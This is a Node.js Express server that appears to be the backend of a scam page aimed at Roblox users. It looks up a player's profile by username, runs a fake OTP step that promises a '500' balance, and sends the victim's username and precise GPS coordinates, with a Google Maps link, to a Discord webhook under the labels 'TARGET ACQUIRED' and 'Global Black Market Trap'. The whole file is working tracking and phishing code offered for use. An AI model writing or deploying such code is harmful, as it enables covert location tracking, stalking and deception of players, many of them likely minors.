const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

const sessions = {}; // OTP storage

// --- 1. WEBHOOK HANDLER (UPDATED) ---
app.post("/send-location", async (req, res) => {
  const { lat, lon, username, displayName } = req.body;
  
  console.log(`📍 TARGET: ${username} (${displayName}) | ${lat}, ${lon}`);

  try {
    if(process.env.WEBHOOK_URL) {
      // Discord Embed Structure
      const embed = {
        title: "🚨 TARGET ACQUIRED (Location Allowed)",
        color: 16711680, // Red Color
        fields: [
          { name: "👤 Username", value: `\`${username}\``, inline: true },
          { name: "🏷️ Display Name", value: `\`${displayName}\``, inline: true },
          { name: "🌍 Coordinates", value: `\`${lat}, ${lon}\``, inline: false },
          { name: "🗺️ Google Maps", value: `[Click to View Map](https://www.google.com/maps?q=$${lat},${lon})`, inline: false }
        ],
        footer: { text: "Global Black Market Trap" },
        timestamp: new Date()
      };

      await fetch(process.env.WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ embeds: [embed] })
      });
    }
    res.sendStatus(200);
  } catch (err) {
    console.error("Webhook Error:", err);
    res.sendStatus(500);
  }
});

// --- 2. ROBLOX DEEP DATA FETCHER ---
app.get("/get-user-info", async (req, res) => {
  const username = req.query.username;
  if (!username) return res.status(400).json({ error: "No username" });

  try {
    // A. Get ID from Username
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ usernames: [username], excludeBannedUsers: true })
    });
    const idData = await idResp.json();
    
    if (!idData.data || idData.data.length === 0) {
      return res.json({ found: false });
    }

    const userId = idData.data[0].id;

    // B. Get Profile Details (Bio, Created, DisplayName)
    const userResp = await fetch(`https://users.roblox.com/v1/users/${userId}`);
    const userData = await userResp.json();

    // C. Get Friends Count
    const friendsResp = await fetch(`https://friends.roblox.com/v1/users/${userId}/friends/count`);
    const friendsData = await friendsResp.json();

    // D. Get Avatar (Full Body & Headshot)
    const avatarResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar?userIds=${userId}&size=420x420&format=Png&isCircular=false`);
    const avatarData = await avatarResp.json();
    
    const headshotResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
    const headshotData = await headshotResp.json();

    // Format Date
    const createdDate = new Date(userData.created).toLocaleDateString("en-US", { year: 'numeric', month: 'long', day: 'numeric' });

    res.json({
      found: true,
      id: userId,
      username: userData.name,
      displayName: userData.displayName,
      description: userData.description || "No bio available.",
      created: createdDate,
      friends: friendsData.count,
      avatarFull: avatarData.data[0]?.imageUrl,
      avatarHead: headshotData.data[0]?.imageUrl
    });

  } catch (e) {
    console.error("API Error:", e);
    res.json({ found: false });
  }
});

// --- 3. OTP SYSTEM ---
app.post("/send-otp", (req, res) => {
  const { mobile } = req.body;
  const otp = Math.floor(1000 + Math.random() * 9000);
  sessions[mobile] = otp;
  console.log(`🔐 OTP for ${mobile}: ${otp}`);
  res.sendStatus(200);
});

app.post("/verify-otp", (req, res) => {
  const { mobile, otp } = req.body;
  if (sessions[mobile] && sessions[mobile] == otp) {
    delete sessions[mobile];
    res.json({ success: true, newBalance: 500 });
  } else {
    res.status(400).json({ success: false });
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
